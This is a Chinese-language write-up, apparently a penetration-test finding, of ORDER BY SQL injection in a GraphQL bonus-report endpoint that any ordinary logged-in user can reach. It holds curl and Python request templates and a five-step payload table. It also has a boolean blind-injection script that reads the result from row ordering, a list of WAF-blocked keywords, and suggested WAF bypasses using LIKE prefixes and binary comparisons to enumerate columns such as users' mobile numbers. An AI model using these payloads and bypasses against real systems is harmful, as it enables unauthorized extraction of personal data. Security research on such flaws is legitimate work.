# /APIV2/GraphQL team_bonus_system_report.order_field 原生 ORDER BY 注入

## 定性
- 类别：query parameter validation（SQL 注入 / ORDER BY 拼接）
- 严重度：High（盲注读库面；任意 SQL 表达式已确认被执行）
- 入口：`POST https://<HOST>/APIV2/GraphQL?l=zh-cn&pf=web&udid=<any>`
- 注入点：`User.user_bonus_system.team_bonus_system_report(input:{order_field:"<INJECT>"})`

## 前置
1. 目标 GraphQL 端点可达（PHP/5.6.40 + nginx + 大池亿盾 CDN 的站群形态）。
2. **一个普通用户账号的 `authorization` token 即可**，不需要管理员；
   该字段只做「已登录」校验，不做输入类型/白名单校验。
3. `Content-Type: application/json`。
4. 本机/平台有代理时加 `--noproxy '*'`（否则代理页会把 200/403 判据污染成假阴性）。

## 请求模板

```bash
curl -sk --noproxy '*' -X POST \
  -H 'content-type: application/json' \
  -H 'authorization: <普通用户 token>' \
  --data '{"query":"{ a0: User { user_bonus_system { team_bonus_system_report(input:{order_field:\"user_account\",current_page:1}) { page{total} team_report{user_account} } } } }"}' \
  'https://<HOST>/APIV2/GraphQL?l=zh-cn&pf=web&udid=anything'
```

python 里构造更省事（避免 JSON 双层转义）：

```python
import json, requests
URL = "https://<HOST>/APIV2/GraphQL?l=zh-cn&pf=web&udid=x"
TPL = ('{ a0: User { user_bonus_system { team_bonus_system_report('
       'input:{order_field:%s,current_page:1}) '
       '{ page{total} team_report{user_account} } } } }')

def call(order_field, token):
    body = {"query": TPL % json.dumps(order_field)}
    return requests.post(URL, json=body, timeout=20,
                         headers={"authorization": token},
                         proxies={"http": None, "https": None})
```

## 复现五步（逐步递进，每步都要留证据）

| # | order_field | 期望响应 | 证明了什么 |
|---|---|---|---|
| 1 | `user_account` | 200，`page.total=N`，team_report 按 user_account 倒序 | 基线，接口可达 |
| 2 | `user_account asc` | 200，`{"errors":[{"message":"资料存取错误","category":"user","error_code":10003}]}` | 字符串进入 SQL 语法层（拼成 `... asc DESC` 报语法错），不是枚举白名单 |
| 3 | `(select 1)` | 200，正常业务数据 | 子查询被真实求值 |
| 4 | `case when 1=1 then user_account else md5(user_account) end` | 200，行序 = user_account 倒序 | 表达式可控排序结果 |
| 5 | `case when 1=2 then user_account else md5(user_account) end` | 200，行序 = md5(user_account) 倒序 | **布尔盲注判据成立**（同表达式条件翻转 → 行序稳定改变，可重复） |

补充探针（确认作用域）：`(select mobile_number) like '1%'` → 200 正常数据，
说明外层查询存在 `mobile_number` 列且相关子查询/DML 表达式可访问，为逐值枚举提供真实列。

## 判据（严格区分「注入」与「WAF」）
- **成立**：① 合法列名 200 + 正常行；② 表达式形态使行序在 `cond 真/假` 两态间稳定切换（建议记录两次完整行序数组，互不相等且各自可重复）。
- **不成立**：任何 order_field 值都返回同一行序、或 payload 一律 403 且正文是拦截页 → 判 WAF 命中，不是「无注入」。
- 统一错误体 `error_code:10003 / 资料存取错误` 是语法层被拒的粗粒度报错通道，不能用于回显数据。

## WAF 行为（本项目实测，属统一拦截层）
以下内容一律 **403 拦截页**（`<!doctype html>` / `<!DOCTYPE html lang="zh-Hant">`），不是 SQL 报错：

```
sleep(  benchmark(  ascii(  substr(  concat(  database()  version()
information_schema  union select  以及任何 "select ... from"
```

结论：经典的 `substr(...,1,1)` 逐字符 + `select ... from` 取表路线在该 WAF 下不通；
**绕过方向**（未实测，留给后续）：
- 不出现 `substr/ascii/concat`，改用 `LIKE` 前缀比较直接判真：
  `case when (mobile_number like '1%') then user_account else md5(user_account) end`
  逐位递增前缀即可枚举字符串；
- 用 `case when (col > 'M') ...` 二分比较代替截取函数；
- 相关子查询取同作用域列已证明可用（`(select mobile_number)`），优先在本查询作用域内枚举，
  避免触发 `select ... from` 关键字。

## 盲注骨架

```python
def order(cond, token):
    payload = f"case when ({cond}) then user_account else md5(user_account) end"
    r = call(payload, token)
    return [row["user_account"] for row in
            r.json()["data"]["a0"]["user_bonus_system"]["team_bonus_system_report"]["team_report"]]

TRUE_ORDER  = order("1=1", TOKEN)   # 真分支基准
FALSE_ORDER = order("1=2", TOKEN)   # 假分支基准
assert TRUE_ORDER != FALSE_ORDER

def is_true(cond, token):
    return order(cond, token) == TRUE_ORDER
```
注意：行数少（本例 total=4）时行序碰撞概率上升，判定前先确认 `TRUE_ORDER != FALSE_ORDER`；
行数多时可直接比首行。

## 失败时的常见原因
- 拿 403 当结论：是 WAF（有拦截页正文），换布尔判据，不要写「注入不存在」。
- 无 token 直接测：该字段会回 `error_code 10004 用户尚未登入`，误判为不可注入 → 用普通账号登录后再测。
- 代理污染：本地/平台代理把请求拦成 200 空 data 或自造 403 → 用 `--noproxy '*'` / `trust_env=False` 直连。
- 只在 `order_field` 传裸 `'` 测：本接口不会回 SQL 报错，需用步骤 2/4/5 的语法与行序判据。

## 影响
任意可执行 SQL 表达式（排序侧盲注）→ 可在当前查询作用域内枚举列值（账号、手机号等），
属数据泄露面；若后续绕过 `select ... from` 限制即可跨表读库。仅凭普通用户权限即可触达，
与同端点未认证配置泄露（Config / DomainListV2）叠加后信息面更大。